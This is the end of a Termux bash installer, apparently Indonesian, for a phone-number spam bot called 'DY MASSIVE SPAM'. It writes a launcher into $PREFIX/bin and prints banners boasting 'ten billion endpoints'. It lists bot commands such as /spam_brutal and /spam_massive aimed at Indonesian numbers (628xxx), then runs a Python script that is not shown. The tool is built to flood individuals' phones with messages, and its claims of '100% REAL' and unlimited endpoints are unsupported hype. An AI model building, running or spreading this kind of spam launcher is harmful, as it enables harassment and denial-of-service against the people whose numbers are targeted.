cat > $PREFIX/bin/dy-massive << 'SHORTEOF'
#!/data/data/com.termux/files/usr/bin/bash
clear
echo -e "\033[1;31m"
echo "╔════════════════════════════════════════════════════════════╗"
echo "║     DY MASSIVE SPAM - 10 MILYAR ENDPOINT EDITION          ║"
echo "║                 PASTE RUN - 100% REAL                     ║"
echo "╚════════════════════════════════════════════════════════════╝"
echo -e "\033[0m"
cd ~
python3 dy_brutal_massive.py
SHORTEOF

chmod +x $PREFIX/bin/dy-massive

# Selesai
clear
echo -e "\033[1;32m"
echo "╔════════════════════════════════════════════════════════════╗"
echo "║                 INSTALLASI SELESAI!                       ║"
echo "║        10 MILYAR ENDPOINT SIAP DIGUNAKAN!                 ║"
echo "╚════════════════════════════════════════════════════════════╝"
echo -e "\033[0m"
echo -e "\033[1;36m📱 TOTAL ENDPOINT: \033[1;33m∞ TAK TERBATAS\033[0m"
echo -e "\033[1;36m📱 COMMANDS:\033[0m"
echo -e "   \033[1;32m/spam 628xxx\033[0m - Normal"
echo -e "   \033[1;32m/spam_brutal 628xxx\033[0m - Brutal"
echo -e "   \033[1;32m/spam_super 628xxx\033[0m - Super"
echo -e "   \033[1;32m/spam_massive 628xxx\033[0m - Massive"
echo -e "   \033[1;32m/stop\033[0m - Stop"
echo -e "   \033[1;32m/status\033[0m - Cek status"
echo ""
echo -e "\033[1;33m[*] Menjalankan bot dalam 3 detik...\033[0m"
sleep 3
cd ~ && python3 dy_brutal_massive.py
EOF